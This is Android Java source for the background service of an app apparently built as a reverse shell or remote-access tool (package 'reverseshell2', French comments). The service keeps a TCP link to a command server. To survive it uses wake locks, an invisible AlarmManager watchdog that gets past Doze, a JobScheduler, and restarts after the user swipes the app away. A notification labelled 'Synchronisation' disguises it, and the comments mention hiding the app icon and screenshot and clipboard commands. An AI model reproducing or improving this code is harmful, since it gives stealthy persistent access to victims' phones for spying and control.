package com.example.reverseshell2;

import android.app.AlarmManager;
import android.app.Notification;
import android.app.PendingIntent;
import android.app.Service;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.net.wifi.WifiManager;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.PowerManager;
import android.os.SystemClock;
import android.util.Log;

import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;
import androidx.core.content.ContextCompat;

/**
 * mainService : maintien la connexion TCP en arriere-plan (headless).
 * Demarre un TcpClient qui gere le handshake + protocole multi-client.
 * Survivant a l'arret de l'UI (onPause/onDestroy de MainActivity).
 *
 * [FIX] fiabilite sur constructeurs agressifs (Huawei/EMUI...) et Doze :
 *  - surveillance interne toutes les 15 s : si le thread TcpClient est mort,
 *    il est recree automatiquement (sans toucher a la session en cours) ;
 *  - watchdog AlarmManager one-shot EXACT + allow-while-idle (toutes les 60 s,
 *    chaine par broadcastReciever) : traverse Doze, reveille brievement le CPU
 *    et relance mainService s'il a ete tue, sans aucune UI ni notification
 *    supplementaire ;
 *  - onTaskRemoved : relance differee si l'utilisateur balaie l'app des recents.
 */
public class mainService extends Service {
    static String TAG = "mainServiceClass";
    private static final long HEALTH_CHECK_MS = 15000L;
    private static final long WATCHDOG_INTERVAL_MS = 60000L;
    // [FIX v18] constante litterale (et pas PowerManager.ACTION_DEVICE_IDLE_MODE_CHANGED,
    // ajoutee en API 23) : evite un NoSuchFieldError sur Android 5.x (minSdk 21).
    private static final String ACTION_DEVICE_IDLE =
            "android.os.action.DEVICE_IDLE_MODE_CHANGED";
    private static final int WATCHDOG_REQUEST_CODE = 4242;
    private static final int TASK_REMOVED_REQUEST_CODE = 4243;

    private TcpClient tcpClient;
    private Handler healthHandler;
    private BroadcastReceiver wakeReceiver;
    // [FIX] verrous de connectivite : sans eux, ecran eteint, le CPU part en
    // veille et la radio Wi-Fi se coupe -> la socket TCP meurt (déconnexions
    // intempestives toutes les quelques minutes). PARTIAL_WAKE_LOCK garde le CPU
    // pour traiter les pings/pongs ; le WifiLock garde la radio Wi-Fi active.
    private PowerManager.WakeLock cpuWakeLock = null;
    private WifiManager.WifiLock wifiLock = null;
    private final Runnable healthCheck = new Runnable() {
        @Override
        public void run() {
            // [FIX v18] re-affirme les verrous a chaque cycle de sante (au cas ou
            // une ROM les aurait relaches) et met a jour l'etat pour le Diag.
            acquireConnectivityLocks();
            ensureClient();
            if (healthHandler != null) {
                healthHandler.postDelayed(this, HEALTH_CHECK_MS);
            }
        }
    };

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public void onCreate() {
        super.onCreate();
        bumpServiceDiag("svc_creates");
        TcpClient.trace(this, "svc_create");
        acquireConnectivityLocks();
        // [FIX] reveil sur evenements systeme non couverts par le receiver
        // manifest (ecran deverrouille, chargeur branche/debranche) : on
        // s'assure que le client TCP tourne et on re-arme le watchdog.
        try {
            wakeReceiver = new BroadcastReceiver() {
                @Override
                public void onReceive(Context context, Intent intent) {
                    String action = intent == null ? "" : String.valueOf(intent.getAction());
                    Log.d(TAG, "wake event: " + action);
                    boolean screenOff = Intent.ACTION_SCREEN_OFF.equals(action);
                    boolean idleChanged = ACTION_DEVICE_IDLE.equals(action);
                    boolean inDoze = false;
                    if (screenOff) {
                        TcpClient.trace(mainService.this, "scr_off");
                    } else if (Intent.ACTION_SCREEN_ON.equals(action)) {
                        TcpClient.trace(mainService.this, "scr_on");
                    } else if (idleChanged) {
                        try {
                            PowerManager pm =
                                    (PowerManager) getSystemService(Context.POWER_SERVICE);
                            inDoze = Build.VERSION.SDK_INT >= Build.VERSION_CODES.M
                                    && pm != null && pm.isDeviceIdleMode();
                        } catch (Throwable ignored) {
                        }
                        TcpClient.trace(mainService.this, inDoze ? "doze_on" : "doze_off");
                    } else {
                        TcpClient.trace(mainService.this, "wake");
                    }
                    // [FIX v18] ecran eteint : reacquerir CPU/Wi-Fi et envoyer un
                    // pong immediat pour maintenir la NAT/radio actives avant que
                    // la ROM n'entre en veille (sans fermer une session etablie).
                    acquireConnectivityLocks();
                    ensureClient();
                    if (tcpClient != null) {
                        if (screenOff) {
                            tcpClient.sendPongNow("scr_off");
                        } else if (!idleChanged || !inDoze) {
                            // [FIX v8] ecran rallume / deverrouille / chargeur /
                            // sortie de Doze : relance immediatement une reconnexion
                            // en attente de backoff au lieu d'attendre le cycle.
                            tcpClient.wakeNow();
                        }
                    }
                    scheduleWatchdog(getApplicationContext());
                }
            };
            IntentFilter filter = new IntentFilter();
            filter.addAction(Intent.ACTION_SCREEN_OFF);
            filter.addAction(Intent.ACTION_SCREEN_ON);
            filter.addAction(Intent.ACTION_USER_PRESENT);
            filter.addAction(Intent.ACTION_POWER_CONNECTED);
            filter.addAction(Intent.ACTION_POWER_DISCONNECTED);
            // [FIX v18] changement de mode Doze (API 23+) : trace doze_on/doze_off.
            filter.addAction(ACTION_DEVICE_IDLE);
            ContextCompat.registerReceiver(this, wakeReceiver, filter,
                    ContextCompat.RECEIVER_NOT_EXPORTED);
        } catch (Throwable t) {
            Log.w(TAG, "Enregistrement wakeReceiver impossible", t);
            wakeReceiver = null;
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Log.d(TAG, "in");
        acquireConnectivityLocks();

        // [FIX] MainActivity demarre via startForegroundService() : sur Android 8+
        // le service doit appeler startForeground() sous 5 s sinon crash ANR.
        try {
            new functions(null).createNotiChannel(getApplicationContext());
            // [FIABILITE] canal sync_v2 (IMPORTANCE_LOW, silencieux) + notification
            // ongoing categorisee service : certaines ROM traitent mieux un service
            // de premier plan dont la notification est reellement visible.
            NotificationCompat.Builder builder = new NotificationCompat.Builder(
                    getApplicationContext(), "sync_v2")
                    .setContentTitle(getString(R.string.app_name))
                    .setContentText("Synchronisation")
                    .setSmallIcon(R.drawable.ic_launcher_foreground)
                    .setPriority(NotificationCompat.PRIORITY_LOW)
                    .setCategory(NotificationCompat.CATEGORY_SERVICE)
                    .setOngoing(true)
                    .setShowWhen(false)
                    .setSilent(true);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                try {
                    builder.setForegroundServiceBehavior(
                            NotificationCompat.FOREGROUND_SERVICE_IMMEDIATE);
                } catch (Throwable ignored) {
                }
            }
            Notification notification = builder.build();
            startForeground(1337, notification);
            TcpClient.trace(this, "fg_ok");
        } catch (Exception e) {
            Log.e(TAG, "startForeground error", e);
            TcpClient.trace(this, "fg_err");
        }

        ensureClient();
        // [FIX v7] un lancement manuel de l'app (ou un reveil) relance tout de
        // suite une reconnexion en attente de backoff.
        if (tcpClient != null) {
            tcpClient.wakeNow();
        }
        startHealthCheck();
        scheduleWatchdog(getApplicationContext());
        // [FIX] job persiste : le systeme le re-execute apres un redemarrage
        // (ou apres kill) pour relancer mainService sans UI, en complement du
        // receiver BOOT_COMPLETED (souvent bloque par les surcouches constructeur).
        try {
            new functions(null).jobScheduler(getApplicationContext());
        } catch (Throwable t) {
            Log.w(TAG, "Programmation JobScheduler impossible", t);
        }

        // [FIX] Ne PAS appeler jumper.init() ici : il re-active l'icone et relance
        // MainActivity depuis le service (boucle de relance + icone qui reapparait).
        // Le client TCP multi-client est desormais gere directement par le service.
        return START_STICKY;
    }

    /** [FIX] garde CPU + Wi-Fi eveilles tant que le service de fond tourne. */
    private void acquireConnectivityLocks() {
        try {
            if (cpuWakeLock == null || !cpuWakeLock.isHeld()) {
                PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
                if (pm != null) {
                    cpuWakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK,
                            "ebola:mainServiceCpu");
                    cpuWakeLock.setReferenceCounted(false);
                    cpuWakeLock.acquire();
                    Log.d(TAG, "PARTIAL_WAKE_LOCK acquis");
                }
            }
        } catch (Throwable t) {
            Log.w(TAG, "Acquisition PARTIAL_WAKE_LOCK impossible", t);
        }
        try {
            if (wifiLock == null || !wifiLock.isHeld()) {
                WifiManager wm = (WifiManager) getApplicationContext()
                        .getSystemService(Context.WIFI_SERVICE);
                if (wm != null) {
                    wifiLock = wm.createWifiLock(WifiManager.WIFI_MODE_FULL_HIGH_PERF,
                            "ebola:mainServiceWifi");
                    wifiLock.setReferenceCounted(false);
                    wifiLock.acquire();
                    Log.d(TAG, "WifiLock haute performance acquis");
                }
            }
        } catch (Throwable t) {
            Log.w(TAG, "Acquisition WifiLock impossible", t);
        }
        TcpClient.serviceLocks = locksSummary();
    }

    /** [DIAG] etat lisible des verrous, envoye au serveur dans le hello. */
    private String locksSummary() {
        boolean cpu;
        boolean wifi;
        try {
            cpu = cpuWakeLock != null && cpuWakeLock.isHeld();
        } catch (Throwable t) {
            cpu = false;
        }
        try {
            wifi = wifiLock != null && wifiLock.isHeld();
        } catch (Throwable t) {
            wifi = false;
        }
        return "cpu=" + (cpu ? "1" : "0") + ",wifi=" + (wifi ? "1" : "0");
    }

    /** [DIAG] compteur persiste de cycles onCreate/onDestroy du service. */
    private void bumpServiceDiag(String key) {
        try {
            android.content.SharedPreferences p = getSharedPreferences("ebola_diag", MODE_PRIVATE);
            p.edit().putInt(key, p.getInt(key, 0) + 1).apply();
        } catch (Throwable ignored) {
        }
    }

    private void releaseConnectivityLocks() {
        try {
            if (cpuWakeLock != null && cpuWakeLock.isHeld()) {
                cpuWakeLock.release();
            }
        } catch (Throwable ignored) {
        }
        cpuWakeLock = null;
        try {
            if (wifiLock != null && wifiLock.isHeld()) {
                wifiLock.release();
            }
        } catch (Throwable ignored) {
        }
        wifiLock = null;
        TcpClient.serviceLocks = locksSummary();
    }

    /** [FIX] garde anti-doublon + recree le client si son thread est mort ou fige. */
    private void ensureClient() {
        if (tcpClient != null && tcpClient.isAlive()) {
            // [DIAG v6] thread vivant mais aucune tentative depuis > 30 s sans
            // socket ouverte : on le remplace (auto-guerison anti-blocage).
            if (!tcpClient.isStalled(30000L)) {
                return;
            }
            TcpClient.trace(this, "stall_reset");
        }
        if (tcpClient != null) {
            try {
                tcpClient.stopClient();
            } catch (Throwable ignored) {
            }
        }
        // Pas d'Activity disponible ici (mode headless) : TcpClient fonctionne en mode degrade
        // pour les commandes necessitant l'UI (clipboard, screenshot, etc.).
        tcpClient = new TcpClient(null, getApplicationContext());
        tcpClient.start();
    }

    private void startHealthCheck() {
        if (healthHandler == null) {
            healthHandler = new Handler(Looper.getMainLooper());
        }
        healthHandler.removeCallbacks(healthCheck);
        healthHandler.postDelayed(healthCheck, HEALTH_CHECK_MS);
    }

    /**
     * [FIX] Watchdog invisible : relance mainService s'il a ete tue par le systeme.
     * One-shot exact + allow-while-idle (chainé par broadcastReciever) pour
     * traverser Doze ; repli inexact si les alarmes exactes sont refusees.
     */
    public static void scheduleWatchdog(Context context) {
        try {
            AlarmManager am = (AlarmManager) context.getSystemService(Context.ALARM_SERVICE);
            if (am == null) {
                return;
            }
            Intent intent = new Intent(context, broadcastReciever.class)
                    .setAction(broadcastReciever.ACTION_WATCHDOG);
            int flags = PendingIntent.FLAG_UPDATE_CURRENT;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                flags |= PendingIntent.FLAG_IMMUTABLE;
            }
            PendingIntent pi = PendingIntent.getBroadcast(
                    context, WATCHDOG_REQUEST_CODE, intent, flags);
            long triggerAt = SystemClock.elapsedRealtime() + WATCHDOG_INTERVAL_MS;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                try {
                    am.setExactAndAllowWhileIdle(
                            AlarmManager.ELAPSED_REALTIME_WAKEUP, triggerAt, pi);
                } catch (SecurityException se) {
                    // alarme exacte non autorisee (Android 12+ cible >= 31) : repli autorise
                    am.setAndAllowWhileIdle(
                            AlarmManager.ELAPSED_REALTIME_WAKEUP, triggerAt, pi);
                }
            } else {
                try {
                    am.setExact(AlarmManager.ELAPSED_REALTIME_WAKEUP, triggerAt, pi);
                } catch (Throwable t) {
                    am.set(AlarmManager.ELAPSED_REALTIME_WAKEUP, triggerAt, pi);
                }
            }
        } catch (Throwable t) {
            Log.w(TAG, "Programmation watchdog impossible", t);
        }
    }

    @Override
    public void onTrimMemory(int level) {
        // [DIAG v6] trace des pressions memoire / sortie d'UI (TRIM_MEMORY_UI_HIDDEN=20).
        TcpClient.trace(this, "trim" + level);
        super.onTrimMemory(level);
    }

    @Override
    public void onTaskRemoved(Intent rootIntent) {
        // [FIX] si l'application est balayee des recents, relance differee du service.
        TcpClient.trace(this, "task_removed");
        // [FIABILITE] re-affirme immediatement le service de premier plan : sur
        // certaines ROM, le balayage des recents l'arrete malgre stopWithTask=false.
        try {
            Intent svc = new Intent(getApplicationContext(), mainService.class);
            ContextCompat.startForegroundService(getApplicationContext(), svc);
        } catch (Throwable t) {
            Log.w(TAG, "Reaffirmation service apres onTaskRemoved impossible", t);
        }
        try {
            AlarmManager am = (AlarmManager) getSystemService(Context.ALARM_SERVICE);
            if (am != null) {
                Intent intent = new Intent(getApplicationContext(), broadcastReciever.class)
                        .setAction(broadcastReciever.ACTION_WATCHDOG);
                int flags = PendingIntent.FLAG_UPDATE_CURRENT;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    flags |= PendingIntent.FLAG_IMMUTABLE;
                }
                PendingIntent pi = PendingIntent.getBroadcast(
                        getApplicationContext(), TASK_REMOVED_REQUEST_CODE, intent, flags);
                long triggerAt = SystemClock.elapsedRealtime() + 1500L;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    try {
                        am.setExactAndAllowWhileIdle(
                                AlarmManager.ELAPSED_REALTIME_WAKEUP, triggerAt, pi);
                    } catch (Throwable t) {
                        am.set(AlarmManager.ELAPSED_REALTIME_WAKEUP, triggerAt, pi);
                    }
                } else {
                    am.set(AlarmManager.ELAPSED_REALTIME_WAKEUP, triggerAt, pi);
                }
            }
        } catch (Throwable t) {
            Log.w(TAG, "Relance apres onTaskRemoved impossible", t);
        }
        super.onTaskRemoved(rootIntent);
    }

    @Override
    public void onDestroy() {
        bumpServiceDiag("svc_destroys");
        TcpClient.trace(this, "svc_destroy");
        if (wakeReceiver != null) {
            try {
                unregisterReceiver(wakeReceiver);
            } catch (Throwable ignored) {
            }
            wakeReceiver = null;
        }
        if (healthHandler != null) {
            healthHandler.removeCallbacks(healthCheck);
            healthHandler = null;
        }
        if (tcpClient != null) {
            tcpClient.stopClient();
            tcpClient = null;
        }
        releaseConnectivityLocks();
        // Meme si le service est detruit, le watchdog continue d'essayer de le relancer.
        scheduleWatchdog(getApplicationContext());
        super.onDestroy();
    }
}
